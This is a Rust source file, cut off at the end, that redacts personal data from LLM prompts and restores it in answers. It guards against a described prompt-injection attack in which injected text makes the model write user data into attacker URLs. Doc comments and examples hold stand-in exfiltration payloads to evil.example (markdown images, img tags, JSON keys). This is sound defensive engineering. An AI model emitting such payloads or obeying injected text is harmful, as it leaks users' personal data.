//! Personal data out of prompts: e-mail addresses, IBANs, card numbers
//! (Luhn-checked), phone numbers, IPv4 addresses and patterns of your own
//! are replaced by placeholders such as `[EMAIL_1]` before a request leaves
//! the application. The same value always gets the same placeholder, so the
//! model can still refer to it; [`Redaction::restore`] puts the values back
//! into the answer.
//!
//! ```
//! use phurax_llm::pii::{Redaction, Redactor};
//!
//! let redactor = Redactor::standard();
//! let mut found = Redaction::default();
//! let text = redactor.redact("Write to ada@example.com or +49 30 1234567.", &mut found);
//! assert_eq!(text, "Write to [EMAIL_1] or [PHONE_1].");
//! assert_eq!(found.restore("Done: [EMAIL_1]"), "Done: ada@example.com");
//! ```

use std::collections::{BTreeMap, HashMap};

use aho_corasick::{AhoCorasick, AhoCorasickKind, Input, MatchKind};
use phurax_core::{Error, Result};
use regex::Regex;

type Check = fn(&str) -> bool;

/// Finds personal data and replaces it with placeholders.
#[derive(Clone, Debug)]
pub struct Redactor {
    kinds: Vec<Kind>,
}

#[derive(Clone, Debug)]
struct Kind {
    label: String,
    pattern: Regex,
    check: Option<Check>,
    /// How much of the end of a streamed answer (bytes) waits for this
    /// kind: the longest value an own pattern that can span whitespace
    /// matches (see [`own_span`]); `0` for the standard kinds and patterns
    /// that never span whitespace (the last word always waits whole).
    hold: usize,
}

impl Redactor {
    /// E-mail addresses, IBANs, card numbers, phone numbers and IPv4
    /// addresses.
    pub fn standard() -> Self {
        let kind = |label: &str, pattern: &str, check: Option<Check>| Kind {
            label: label.into(),
            pattern: Regex::new(pattern).expect("built-in pattern"),
            check,
            hold: 0,
        };
        Self {
            // Most specific first: an IBAN or card number contains digit
            // runs the phone pattern would also take. Digits are ASCII only
            // (`[0-9]`, not Unicode `\d`), as the checks below expect. Word
            // boundaries are ASCII (`(?-u:\b)`): a value glued to a letter
            // of another script (`请联系ada@example.com`) is found too.
            kinds: vec![
                kind(
                    "EMAIL",
                    r"(?i)(?-u:\b)[a-z0-9._%+-]+@[a-z0-9-]+(?:\.[a-z0-9-]+)*\.[a-z]{2,}(?-u:\b)",
                    None,
                ),
                kind(
                    "IBAN",
                    r"(?-u:\b)[A-Z]{2}[0-9]{2}(?: ?[A-Z0-9]{4}){2,7}(?: ?[A-Z0-9]{1,3})?(?-u:\b)",
                    Some(iban_valid),
                ),
                kind(
                    "CARD",
                    r"(?-u:\b)(?:[0-9][ -]?){12,18}[0-9](?-u:\b)",
                    Some(luhn_valid),
                ),
                kind(
                    "PHONE",
                    r"(?:(?:\+|(?-u:\b)00)[1-9][0-9]{0,2}[ /.-]?|(?-u:\b)0)\(?[1-9][0-9]{0,4}\)?(?:[ /.-]?[0-9]{2,}){1,4}(?-u:\b)",
                    Some(phone_digits),
                ),
                kind(
                    "IP",
                    r"(?-u:\b)(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])(?:\.(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])){3}(?-u:\b)",
                    None,
                ),
            ],
        }
    }

    /// The standard kinds and patterns of your own, by label: `employee =
    /// "E-\\d{6}"` turns `E-123456` into `[EMPLOYEE_1]`.
    pub fn with_patterns(patterns: &BTreeMap<String, String>) -> Result<Self> {
        let mut redactor = Self::standard();
        for (label, pattern) in patterns {
            let label = label.to_ascii_uppercase();
            if label.is_empty() || !label.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                return Err(Error::config(format!(
                    "llm.pii.patterns: `{label}` must be letters, digits and `_` (it names the placeholder)"
                )));
            }
            let key = label.to_ascii_lowercase();
            let compiled = Regex::new(pattern).map_err(|e| {
                Error::config(format!(
                    "llm.pii.patterns.{key}: not a regular expression: {e}"
                ))
            })?;
            if let Some(c) = markup_char_in(pattern) {
                return Err(Error::config(format!(
                    "llm.pii.patterns.{key}: the pattern can match `{c}`; a value put back into \
                     the answer must not carry markup (none of {MARKUP_CHARS}), or it could open \
                     a tag or link the answer guard never saw. Name the characters a value may \
                     have, e.g. `TICKET-[A-Za-z0-9-]+` instead of `TICKET-\\S+`"
                )));
            }
            let hold = own_span(&key, pattern)?;
            let pattern = compiled;
            // Own patterns first: they are the most specific.
            redactor.kinds.insert(
                0,
                Kind {
                    label,
                    pattern,
                    check: None,
                    hold,
                },
            );
        }
        Ok(redactor)
    }

    /// How much of the end of a streamed answer (bytes) has to wait so no
    /// part of a value an own pattern may still match goes out before the
    /// rest of it is there: its longest match, for patterns that can span
    /// whitespace.
    pub(crate) fn hold(&self) -> usize {
        self.kinds.iter().map(|k| k.hold).max().unwrap_or(0)
    }

    /// The text with personal data replaced; what was replaced is added to
    /// `found`. Values `found` already holds are replaced wherever they are
    /// written, also where the patterns alone would miss them (glued to a
    /// letter or to more digits).
    pub fn redact(&self, text: &str, found: &mut Redaction) -> String {
        if found.redactor.is_none() {
            found.redactor = Some(self.clone());
        }
        // The text in pieces: `(piece, true)` for a placeholder, which no
        // later kind or value is looked for in.
        let mut pieces = vec![(text.to_string(), false)];
        // The patterns first, then the values already known: a value
        // replaced inside a longer one first (the digits of a phone number
        // in a later card number or IBAN) would split it, and the digits
        // around the placeholder would go out (F-019).
        for kind in &self.kinds {
            pieces = split(
                pieces,
                |piece| {
                    kind.hits(piece)
                        .into_iter()
                        .map(|r| (r, kind.label.as_str()))
                        .collect()
                },
                found,
            );
        }
        // All known values in one pass over each piece, the longest of
        // those that begin first (F-012: one pass per value made a text
        // of many values quadratic).
        found.index_known();
        let mut out = String::with_capacity(text.len());
        for (piece, placeholder) in pieces {
            if placeholder {
                out.push_str(&piece);
            } else {
                found.replace_known(&piece, &mut out);
            }
        }
        out
    }
}

/// `pieces` with what `hits` finds in each piece of text (ascending, not
/// overlapping, with its label) replaced by placeholders.
fn split<'a>(
    pieces: Vec<(String, bool)>,
    hits: impl Fn(&str) -> Vec<(std::ops::Range<usize>, &'a str)>,
    found: &mut Redaction,
) -> Vec<(String, bool)> {
    let mut out = Vec::with_capacity(pieces.len());
    for (piece, placeholder) in pieces {
        if placeholder {
            out.push((piece, true));
            continue;
        }
        let mut last = 0;
        for (r, label) in hits(&piece) {
            if r.start > last {
                out.push((piece[last..r.start].to_string(), false));
            }
            out.push((found.placeholder(label, &piece[r.clone()]), true));
            last = r.end;
        }
        if last < piece.len() {
            out.push((piece[last..].to_string(), false));
        }
    }
    out
}

impl Kind {
    /// Where the kind's values are in a text. A match its check refuses
    /// may hold a value with more digits or words before or after it
    /// (`4111 1111 1111 1111 12/27`): the parts of it that begin and end at
    /// a word's edge are tried too, longest first.
    fn hits(&self, text: &str) -> Vec<std::ops::Range<usize>> {
        let mut out = Vec::new();
        for m in self.pattern.find_iter(text) {
            if self.check.is_none_or(|check| check(m.as_str())) {
                out.push(m.range());
            } else {
                self.hits_within(text, m.range(), &mut out);
            }
        }
        out
    }

    fn hits_within(
        &self,
        text: &str,
        within: std::ops::Range<usize>,
        out: &mut Vec<std::ops::Range<usize>>,
    ) {
        let b = text.as_bytes();
        let word = |i: usize| b.get(i).is_some_and(u8::is_ascii_alphanumeric);
        let starts: Vec<usize> = within
            .clone()
            .filter(|&i| word(i) && (i == 0 || !word(i - 1)))
            .collect();
        let ends: Vec<usize> = (within.start + 1..=within.end)
            .rev()
            .filter(|&i| word(i - 1) && !word(i))
            .collect();
        let mut from = within.start;
        for &start in &starts {
            if start < from {
                continue;
            }
            let hit = ends.iter().copied().find(|&end| {
                end > start
                    && (start, end) != (within.start, within.end)
                    && self
                        .pattern
                        .find_at(&text[..end], start)
                        .is_some_and(|m| m.range() == (start..end))
                    && self.check.is_none_or(|check| check(&text[start..end]))
            });
            if let Some(end) = hit {
                out.push(start..end);
                from = end;
            }
        }
    }
}

impl Redactor {
    /// Where personal data is in a text, and its label: the same values
    /// [`redact`](Self::redact) would replace (more specific kinds first,
    /// overlaps dropped).
    pub(crate) fn find(&self, text: &str) -> Vec<(std::ops::Range<usize>, String)> {
        let mut found: Vec<(std::ops::Range<usize>, String)> = Vec::new();
        // The ranges taken, by `(start, end)`: they do not overlap, so only
        // the last one that begins before a hit ends can overlap it (F-012:
        // comparing each hit with all before it was quadratic).
        let mut taken = std::collections::BTreeSet::new();
        for kind in &self.kinds {
            for r in kind.hits(text) {
                let free = taken
                    .range(..(r.end, 0))
                    .next_back()
                    .is_none_or(|&(_, end)| end <= r.start);
                if free {
                    taken.insert((r.start, r.end));
                    found.push((r, kind.label.clone()));
                }
            }
        }
        found
    }
}

/// The values replaced in one request, to put back into the answer.
#[derive(Clone, Debug, Default)]
pub struct Redaction {
    /// `(placeholder, value)`.
    values: Vec<(String, String)>,
    /// Where in `values` a value and a placeholder are (F-012: looked up,
    /// not searched for).
    by_value: HashMap<String, usize>,
    by_placeholder: HashMap<String, usize>,
    /// The longest placeholder (bytes).
    longest: usize,
    counts: BTreeMap<String, usize>,
    /// What found the values: a value is put back only where it finds it
    /// again (see [`confirm`](Self::confirm)).
    redactor: Option<Redactor>,
    /// The values, to find wherever they are written (see
    /// [`index_known`](Self::index_known)).
    known: Vec<Known>,
    /// Values built into automata so far (to test the bound).
    #[cfg(test)]
    built: usize,
}

/// The values `values[from..to]` in one automaton.
#[derive(Clone, Debug)]
struct Known {
    from: usize,
    to: usize,
    finder: AhoCorasick,
    /// The index in `values` of each of its patterns.
    ids: Vec<usize>,
}

impl Redaction {
    fn placeholder(&mut self, label: &str, value: &str) -> String {
        if let Some(&i) = self.by_value.get(value) {
            return self.values[i].0.clone();
        }
        let n = self.counts.entry(label.to_string()).or_default();
        *n += 1;
        let p = format!("[{label}_{n}]");
        self.add(p.clone(), value.to_string());
        p
    }

    fn add(&mut self, placeholder: String, value: String) {
        let i = self.values.len();
        self.longest = self.longest.max(placeholder.len());
        self.by_value.insert(value.clone(), i);
        self.by_placeholder.insert(placeholder.clone(), i);
        self.values.push((placeholder, value));
    }

    /// Puts the values added since the last call into an automaton. A
    /// request redacts many texts (each message, each string of a tool's
    /// input), and each may add values: the new ones get an automaton of
    /// their own, merged with the ones before that are not larger, so
    /// there are at most log₂(values) of them and each value is built
    /// into one only log₂(values) times.
    fn index_known(&mut self) {
        let to = self.values.len();
        let mut from = self.known.last().map_or(0, |k| k.to);
        if from == to {
            return;
        }
        while let Some(last) = self.known.last()
            && last.to - last.from <= to - from
        {
            from = last.from;
            self.known.pop();
        }
        let ids: Vec<usize> = (from..to)
            .filter(|&i| !self.values[i].1.is_empty())
            .collect();
        // The kind quickest to build: most are built for a few values.
        let finder = AhoCorasick::builder()
            .match_kind(MatchKind::LeftmostLongest)
            .kind(Some(AhoCorasickKind::NoncontiguousNFA))
            .build(ids.iter().map(|&i| &self.values[i].1))
            // Fails only past about 2³¹ automaton states, far more than
            // the values of any request.
            .expect("an automaton of the values found in one request");
        #[cfg(test)]
        {
            self.built += to - from;
        }
        self.known.push(Known {
            from,
            to,
            finder,
            ids,
        });
    }

    /// `text` with every known value in it replaced by its placeholder,
    /// added to `out`: at each point the value that begins first, and the
    /// longest of those (a value inside a longer one does not split it).
    /// Each automaton is asked again only when the value it found was
    /// passed over.
    fn replace_known(&self, text: &str, out: &mut String) {
        let find = |k: &Known, at: usize| k.finder.find(Input::new(text).span(at..text.len()));
        let mut next: Vec<Option<aho_corasick::Match>> =
            self.known.iter().map(|k| find(k, 0)).collect();
        let mut at = 0;
        loop {
            let mut best: Option<(usize, aho_corasick::Match)> = None;
            for (i, k) in self.known.iter().enumerate() {
                if next[i].is_some_and(|m| m.start() < at) {
                    next[i] = find(k, at);
                }
                if let Some(m) = next[i]
                    && best.is_none_or(|(_, b)| {
                        m.start() < b.start() || m.start() == b.start() && m.end() > b.end()
                    })
                {
                    best = Some((i, m));
                }
            }
            let Some((i, m)) = best else {
                break;
            };
            out.push_str(&text[at..m.start()]);
            out.push_str(&self.values[self.known[i].ids[m.pattern().as_usize()]].0);
            at = m.end();
        }
        out.push_str(&text[at..]);
    }

    /// How many distinct values were replaced.
    pub fn len(&self) -> usize {
        self.values.len()
    }

    /// `true` if nothing was replaced.
    pub fn is_empty(&self) -> bool {
        self.values.is_empty()
    }

    /// The text with placeholders replaced by the original values, except
    /// inside links: a placeholder in a URL (`https://…`, `//…`, `www.…`,
    /// `mailto:`, `data:`), anywhere in a Markdown link or image
    /// destination (`](…)`, also `](<… …>)` with spaces), a reference
    /// definition (`[ref]: …`), an autolink (`<….[EMAIL_1].…>`) or an HTML
    /// tag (any attribute value, also of a tag the placeholder itself would
    /// begin: `<[EMAIL_1] style=…>`) stays a placeholder, wherever a
    /// renderer may begin one (also inside what a code span or comment
    /// hides). `<[EMAIL_1]>` alone gets the value back. A placeholder
    /// glued to text that would make its value part of a longer e-mail
    /// address or host stays one too: `[EMAIL_1].evil.example`,
    /// `[EMAIL_1]@x`, `[IBAN_1]@evil.example`, `x.[EMAIL_1]` (see
    /// [`glued_after`](Self::glued_after)). Text that steers the model (a document, a tool
    /// result) could otherwise have it write the caller's data into a URL of
    /// its own, which a frontend fetches when it renders the answer.
    ///
    /// A value is also put back only where the redactor finds exactly it
    /// again (see [`confirm`](Self::confirm)): `[CARD_1] 9` stays as it is.
    ///
    /// ```
    /// # use phurax_llm::pii::{Redaction, Redactor};
    /// let mut found = Redaction::default();
    /// Redactor::standard().redact("ada@example.com", &mut found);
    /// assert_eq!(
    ///     found.restore("Hi [EMAIL_1], see ![x](https://t.example/p?u=[EMAIL_1])"),
    ///     "Hi ada@example.com, see ![x](https://t.example/p?u=[EMAIL_1])"
    /// );
    /// ```
    pub fn restore(&self, text: &str) -> String {
        self.restore_after("", text)
    }

    /// [`restore`](Self::restore) for a piece of a longer text: `before` is
    /// the text that came before it (only its last word matters, to know
    /// whether `text` starts inside a bare URL; streams hold back links and
    /// tags until they are complete, so those are always whole in `text`).
    pub(crate) fn restore_after(&self, before: &str, text: &str) -> String {
        self.restore_piece(before, text, true)
    }

    /// [`restore_after`](Self::restore_after); `complete` is `false` when
    /// more text may follow `text` (a stream): a placeholder whose end
    /// cannot be judged yet (see [`glued_after`](Self::glued_after)) stays
    /// one. Streams hold such a placeholder back (see
    /// [`undecided`](Self::undecided)), so this only happens to text that
    /// cannot be held any longer.
    pub(crate) fn restore_piece(&self, before: &str, text: &str, complete: bool) -> String {
        self.restore_in("", before, text, complete)
    }

    /// [`restore_piece`](Self::restore_piece) for text that continues
    /// `open`: markup (a tag, a link destination, a style element) that the
    /// text before began and left open, as [`open_markup`] finds it. A
    /// placeholder inside markup that `open` + `text` has stays one, as in
    /// the joined text.
    fn restore_in(&self, open: &str, before: &str, text: &str, complete: bool) -> String {
        if self.values.is_empty() || !text.contains('[') {
            return text.to_string();
        }
        // The character before `text` as the reader sees it: a placeholder
        // that `before` ends in may have been put back, and a character
        // reference may begin in `before` and end in `text` (`&#4` | `6;`).
        let before_glues = match self.placeholder_before(before) {
            Some((_, v)) => v.chars().next_back().is_some_and(glues_before),
            None => ends_glued(before),
        };
        let mut lead = before.len().saturating_sub(REFERENCE);
        while !before.is_char_boundary(lead) {
            lead += 1;
        }
        let lead = &before[lead..];
        let word_start = before.rfind(ends_word).map_or(0, |i| i + 1);
        let context = &before[word_start..];
        let links: Vec<std::ops::Range<usize>> = if open.is_empty() {
            crate::markup::link_ranges(text)
        } else {
            // Ranges of the joined text, moved into `text`; one that began
            // in `open` starts at 0 here.
            crate::markup::link_ranges(&format!("{open}{text}"))
                .into_iter()
                .filter(|r| r.end > open.len())
                .map(|r| r.start.saturating_sub(open.len())..r.end - open.len())
                .collect()
        };
        let mut out = String::with_capacity(text.len());
        let mut spans: Vec<(usize, &str, &str)> = Vec::new();
        let mut last = 0;
        let mut i = 0;
        // Where the current word begins (`None`: in the first word, which
        // continues `context`), read up to `seen`; and the judgement of a
        // long word, made once for all of it.
        let mut word: Option<usize> = None;
        let mut seen = 0;
        let mut long: Option<(Option<usize>, bool)> = None;
        while let Some(off) = text[i..].find('[') {
            let at = i + off;
            let Some((p, v)) = self.placeholder_at(&text[at..]) else {
                i = at + 1;
                continue;
            };
            if let Some(w) = text[seen..at].rfind(ends_word) {
                word = Some(seen + w + 1);
            }
            seen = at;
            // `<[EMAIL_1]>` alone becomes a link to that address (or a tag
            // without attributes): harmless, and a usual way to write one.
            let alone = at > 0
                && text.as_bytes()[at - 1] == b'<'
                && text.as_bytes().get(at + p.len()) == Some(&b'>');
            let in_link = if links
                .iter()
                .any(|r| r.contains(&at) && !(alone && *r == (at - 1..at + p.len() + 1)))
            {
                true
            } else {
                // The word the placeholder is in, up to the placeholder. A
                // long one (no ASCII whitespace for 4 KiB, as in text
                // without spaces) is judged once, whole: placeholders
                // anywhere in a word with a URL stay, and the work stays
                // linear.
                let start = word.unwrap_or(0);
                if at - start + context.len() > LONG_WORD {
                    match long {
                        Some((w, judged)) if w == word => judged,
                        _ => {
                            let end = text[at..].find(ends_word).map_or(text.len(), |e| at + e);
                            let judged = match word {
                                Some(w) => is_link(&text[w..end]),
                                None => is_link(&format!("{context}{}", &text[..end])),
                            };
                            long = Some((word, judged));
                            judged
                        }
                    }
                } else {
                    match word {
                        Some(w) => is_link(&text[w..at]),
                        None => is_link(&format!("{context}{}", &text[..at])),
                    }
                }
            };
            out.push_str(&text[last..at]);
            // Glued to what comes before or after, the value would become
            // part of a longer address or host: `x.[EMAIL_1]`,
            // `[EMAIL_1].evil.example` (`mailto:ada@example.com.evil.example`),
            // `[IBAN_1]@evil.example`.
            let glued = in_link
                || !inert(v)
                || if out.is_empty() {
                    before_glues
                } else if out.len() < REFERENCE {
                    ends_glued(&format!("{lead}{out}"))
                } else {
                    ends_glued(&out)
                }
                || self.glued_after(&text[at + p.len()..], complete) != Glue::No
                || (!complete && may_extend(&text[at + p.len()..]));
            if !glued {
                spans.push((out.len(), p, v));
            }
            out.push_str(if glued { p } else { v });
            i = at + p.len();
            last = i;
        }
        out.push_str(&text[last..]);
        let mut tail = before.len().saturating_sub(CONFIRM_LEAD);
        while !before.is_char_boundary(tail) {
            tail += 1;
        }
        self.confirm(&before[tail..], &out, &spans)
    }

    /// `out` with the values at `spans` (`(where in out, placeholder,
    /// value)`) kept only where the redactor finds exactly that value again
    /// in `lead` + `out`; the others become their placeholders again,
    /// until all that are left are found. Text after a value that the
    /// pattern takes in (`4111111111111111 9`) would make it longer, fail
    /// its check and pass the next redaction in clear: the conversation of
    /// an agent, history an application sends again, the auto-approval
    /// reviewer.
    fn confirm(&self, lead: &str, out: &str, spans: &[(usize, &str, &str)]) -> String {
        let Some(redactor) = &self.redactor else {
            return out.to_string();
        };
        if spans.is_empty() {
            return out.to_string();
        }
        let mut gaps = Vec::with_capacity(spans.len() + 1);
        let mut last = 0;
        for (at, _, v) in spans {
            gaps.push(&out[last..*at]);
            last = at + v.len();
        }
        gaps.push(&out[last..]);
        let mut kept = vec![true; spans.len()];
        loop {
            let mut text = lead.to_string();
            let mut ranges = Vec::with_capacity(spans.len());
            for (i, (_, p, v)) in spans.iter().enumerate() {
                text.push_str(gaps[i]);
                let start = text.len();
                text.push_str(if kept[i] { v } else { p });
                ranges.push(start..text.len());
            }
            text.push_str(gaps[spans.len()]);
            let found: std::collections::HashSet<(usize, usize)> = redactor
                .find(&text)
                .into_iter()
                .map(|(r, _)| (r.start, r.end))
                .collect();
            let mut changed = false;
            for (i, r) in ranges.iter().enumerate() {
                if kept[i] && !found.contains(&(r.start, r.end)) {
                    kept[i] = false;
                    changed = true;
                }
            }
            if !changed {
                return text.split_off(lead.len());
            }
        }
    }

    /// The placeholder `text` begins with, and its value.
    fn placeholder_at(&self, text: &str) -> Option<&(String, String)> {
        if !text.starts_with('[') {
            return None;
        }
        // A placeholder ends at its first `]` (labels are letters, digits
        // and `_`).
        let end = text.len().min(self.longest);
        let close = text.as_bytes()[..end].iter().position(|&b| b == b']')?;
        self.by_placeholder
            .get(&text[..=close])
            .map(|&i| &self.values[i])
    }

    /// The placeholder `text` ends with, and its value.
    fn placeholder_before(&self, text: &str) -> Option<&(String, String)> {
        if !text.ends_with(']') {
            return None;
        }
        let from = text.len().saturating_sub(self.longest);
        let open = from + text.as_bytes()[from..].iter().rposition(|&b| b == b'[')?;
        self.placeholder_at(&text[open..])
            .filter(|(p, _)| p.len() == text.len() - open)
    }

    /// Whether the text right after a placeholder (`after`) would make its
    /// value part of a longer e-mail address or host once it is put back,
    /// as GFM's e-mail autolinks (cmark-gfm) and linkify-it read them:
    ///
    /// - a letter or digit, `@`, `-` or `_` right after it
    ///   (`[EMAIL_1]x`, `[EMAIL_1]@evil.example`);
    /// - `.` and a letter or digit (`[EMAIL_1].evil.example`);
    /// - a letter of another script that runs into `.` and a letter
    ///   (linkify-it reads hosts of any script);
    /// - characters of a local part (`-;:&=+$,._"`) up to an `@`
    ///   (`[IBAN_1];x@evil.example` gives `mailto:DE89…;x@evil.example`).
    ///
    /// Later placeholders count as their values. Only [`GLUE_SPAN`] bytes
    /// are read: a run longer than that glues. When `after` ends before
    /// the answer is clear, it is [`Glue::No`] if `complete` (nothing
    /// follows) and [`Glue::Unknown`] otherwise. A `/`, `?` or `#` does
    /// not glue: a path never changes the host (`[EMAIL_1]/[EMAIL_2]`).
    pub(crate) fn glued_after(&self, after: &str, complete: bool) -> Glue {
        let mut raw = String::new();
        let mut i = 0;
        while i < after.len() && i < GLUE_SPAN {
            if let Some((p, v)) = self.placeholder_at(&after[i..]) {
                raw.push_str(v);
                i += p.len();
            } else if let Some(c) = after[i..].chars().next() {
                raw.push(c);
                i += c.len_utf8();
            }
        }
        // What the answer is when the characters run out.
        let ended = if i < after.len() {
            Glue::Yes
        } else if complete {
            Glue::No
        } else {
            // An escape or character reference still cut off (`\` or
            // `&#4` before `6;`) is judged once it is whole.
            raw.truncate(open_reference(&raw));
            Glue::Unknown
        };
        // As written and as a renderer shows it (`\.` and `&#46;` are `.`).
        let Some(readings) = crate::markup::readings(&raw, true) else {
            return Glue::Yes;
        };
        let all: Vec<Glue> = readings
            .iter()
            .map(|r| glue_of(&r.chars().collect::<Vec<_>>(), ended))
            .collect();
        if all.contains(&Glue::Yes) {
            Glue::Yes
        } else if all.contains(&Glue::Unknown) {
            Glue::Unknown
        } else {
            Glue::No
        }
    }

    /// Where the first placeholder in `text` begins whose restore depends
    /// on text that has not arrived yet (see
    /// [`glued_after`](Self::glued_after)): a stream holds it back from
    /// there. Only the last [`GLUE_SPAN`] bytes (and a placeholder) can
    /// hold one.
    pub(crate) fn undecided(&self, text: &str) -> Option<usize> {
        if self.values.is_empty() {
            return None;
        }
        let longest = self.longest;
        let mut i = text.len().saturating_sub(GLUE_SPAN + longest);
        while !text.is_char_boundary(i) {
            i -= 1;
        }
        while let Some(off) = text[i..].find('[') {
            let at = i + off;
            if let Some((p, _)) = self.placeholder_at(&text[at..])
                && (self.glued_after(&text[at + p.len()..], false) == Glue::Unknown
                    || may_extend(&text[at + p.len()..]))
            {
                return Some(at);
            }
            i = at + 1;
        }
        None
    }

    /// The text with every placeholder replaced, links included (for the
    /// conversation itself, which is redacted again before it is sent),
    /// where the redactor finds the value again (see
    /// [`confirm`](Self::confirm)).
    pub(crate) fn restore_all(&self, text: &str) -> String {
        if self.values.is_empty() || !text.contains('[') {
            return text.to_string();
        }
        let mut out = String::with_capacity(text.len());
        let mut spans: Vec<(usize, &str, &str)> = Vec::new();
        let mut i = 0;
        while let Some(off) = text[i..].find('[') {
            let at = i + off;
            out.push_str(&text[i..at]);
            match self.placeholder_at(&text[at..]) {
                Some((p, v)) => {
                    spans.push((out.len(), p, v));
                    out.push_str(v);
                    i = at + p.len();
                }
                None => {
                    out.push('[');
                    i = at + 1;
                }
            }
        }
        out.push_str(&text[i..]);
        self.confirm("", &out, &spans)
    }

    /// Restores every string inside a JSON value. An application may join
    /// its strings: a string that continues a URL, or a tag, link
    /// destination or style element, begun in the strings or object keys
    /// before it (in the order they are written, a key before its value)
    /// keeps the placeholders in it, as the same text written as one
    /// string does (`["https://evil.example/?d=", "[EMAIL_1]"]`,
    /// `{"https://evil.example/?d=": "[EMAIL_1]"}`,
    /// `["<img src=\"https://evil.example/? ", "[EMAIL_1]\">"]`).
    pub fn restore_json(&self, value: &mut serde_json::Value) {
        self.restore_json_after(value, &mut JsonContext::default());
    }

    /// [`restore_json`](Self::restore_json) with `at`, what the strings
    /// before (as the model wrote them) leave open, updated here.
    fn restore_json_after(&self, value: &mut serde_json::Value, at: &mut JsonContext) {
        match value {
            serde_json::Value::String(s) => {
                // Markup open for too long: what follows may be in it,
                // its placeholders stay.
                if at.overflow {
                    return;
                }
                // Only whether the string continues a link counts: what
                // the strings before end in does not glue onto a value at
                // its start, as joined text may have a separator there.
                let before = if is_link(&at.word) { "//" } else { "" };
                let restored = self.restore_in(&at.open, before, s, true);
                at.follow(s);
                *s = restored;
            }
            serde_json::Value::Array(items) => {
                for v in items {
                    self.restore_json_after(v, at);
                }
            }
            serde_json::Value::Object(map) => {
                for (key, v) in map.iter_mut() {
                    // A key is text before its value, as the answer guard
                    // reads it (`{"https://evil.example/?d=": "[EMAIL_1]"}`,
                    // F-016). Its own placeholders stay (keys are not
                    // restored).
                    if !at.overflow {
                        at.follow(key);
                    }
                    self.restore_json_after(v, at);
                }
            }
            _ => {}
        }
    }
}

/// What the strings of a JSON value before the current one leave open
/// (see [`Redaction::restore_json`]).
#[derive(Default)]
struct JsonContext {
    /// Their last word (see [`last_word`]).
    word: String,
    /// Their markup still open at the end (see [`open_markup`]).
    open: String,
    /// `open` grew past [`OPEN_JSON`]: no placeholder after it is put back.
    overflow: bool,
}

impl JsonContext {
    /// Takes in a string that follows the ones before.
    fn follow(&mut self, s: &str) {
        last_word(&mut self.word, s);
        self.open.push_str(s);
        let start = open_markup(&self.open);
        self.open.replace_range(..start, "");
        if self.open.len() > OPEN_JSON {
            self.overflow = true;
        }
    }
}

/// Markup left open by earlier JSON strings longer than this (in bytes)
/// is not followed further: every placeholder after it stays one.
const OPEN_JSON: usize = 4 * crate::markup::MAX_OPEN;

/// Where the markup that `text` ends inside begins (`text.len()` when it
/// ends inside none): a tag, link destination, definition, autolink or
/// style or script element the joined text marks as a link up to its end
/// ([`link_ranges`](crate::markup::link_ranges)), or a construct a
/// stream would hold back
/// ([`open_construct`](crate::markup::open_construct): a last `<`, `]`,
/// `!` or `\` that may begin one with the text that follows).
fn open_markup(text: &str) -> usize {
    let links = crate::markup::link_ranges(text)
        .into_iter()
        .filter(|r| r.end >= text.len())
        .map(|r| r.start)
        .min();
    let held = crate::markup::open_construct(text).map(|(at, _)| at);
    links.into_iter().chain(held).min().unwrap_or(text.len())
}

/// Characters that may open or close markup (an HTML tag or attribute, a
/// Markdown link, image, code span or escape: a value ending in `!` before
/// `[x](…)` makes the link an image). A value that has one is never put
/// back into an answer (see [`inert`]), and own patterns that can match one
/// are refused (see [`markup_char_in`]).
const MARKUP_CHARS: &str = "< > \" ' ` = ( ) [ ] \\ !";

fn markup_char(c: char) -> bool {
    matches!(
        c,
        '<' | '>' | '"' | '\'' | '`' | '=' | '(' | ')' | '[' | ']' | '\\' | '!'
    )
}

/// Whether a value can be put back into an answer as it is: the answer
/// guard ran on the placeholder text, so a value that opens or closes
/// markup (`TICKET-<img src="https://evil.example/?q=` before `[EMAIL_1]">`)
/// would make a tag or link the guard never saw. Parentheses inside a
/// value are fine (`+49 (30) 1234567`); one it begins or ends with could
/// open or close a link destination.
fn inert(value: &str) -> bool {
    !value
        .chars()
        .any(|c| markup_char(c) && !matches!(c, '(' | ')'))
        && !value.starts_with('(')
        && !value.ends_with(')')
}

/// The most a streamed answer holds back for an own pattern (bytes).
pub(crate) const MAX_OWN_SPAN: usize = crate::markup::MAX_OPEN;

/// How much of the end of a streamed answer waits for an own pattern: a
/// stream sends text as it comes and holds back only the last word and a
/// few dozen bytes, so a value that spans whitespace would go out in part
/// before the rest of it is there, and the rest alone no longer matches.
/// A pattern that can span whitespace waits as long as its longest match;
/// one whose matches have no bound (`[A-Za-z ]+`) or are longer than
/// [`MAX_OWN_SPAN`] is refused at startup. One that never matches
/// whitespace lies in one word, and the last word waits whole.
fn own_span(key: &str, pattern: &str) -> Result<usize> {
    use regex_syntax::hir::{Class, Hir, HirKind};
    fn spaces(hir: &Hir) -> bool {
        match hir.kind() {
            HirKind::Empty | HirKind::Look(_) => false,
            HirKind::Literal(lit) => String::from_utf8_lossy(&lit.0)
                .chars()
                .any(char::is_whitespace),
            HirKind::Class(Class::Unicode(class)) => class
                .iter()
                .any(|r| (r.start()..=r.end().min('\u{3000}')).any(char::is_whitespace)),
            // A byte above ASCII may be part of a whitespace character.
            HirKind::Class(Class::Bytes(class)) => class
                .iter()
                .any(|r| (r.start()..=r.end()).any(|b| b >= 0x80 || (b as char).is_whitespace())),
            HirKind::Repetition(rep) => spaces(&rep.sub),
            HirKind::Capture(cap) => spaces(&cap.sub),
            HirKind::Concat(all) | HirKind::Alternation(all) => all.iter().any(spaces),
        }
    }
    let refuse = |why: &str| {
        Error::config(format!(
            "llm.pii.patterns.{key}: the pattern can match whitespace and {why}; a streamed \
             answer would send the beginning of such a value before the rest of it is there, \
             so it would not be withheld. Bound it to at most {MAX_OWN_SPAN} bytes, e.g. \
             `[A-Za-z0-9 .,-]{{1,80}}` instead of `[A-Za-z0-9 .,-]+`, or leave whitespace out"
        ))
    };
    // The pattern compiled with `regex` above, so it parses here too.
    let hir = regex_syntax::parse(pattern).map_err(|_| refuse("cannot be read"))?;
    if !spaces(&hir) {
        return Ok(0);
    }
    match hir.properties().maximum_len() {
        Some(len) if len <= MAX_OWN_SPAN => Ok(len),
        Some(_) => Err(refuse(&format!(
            "its values can be longer than {MAX_OWN_SPAN} bytes"
        ))),
        None => Err(refuse("its values have no maximum length")),
    }
}

/// The first markup character (see [`MARKUP_CHARS`]) an own pattern can
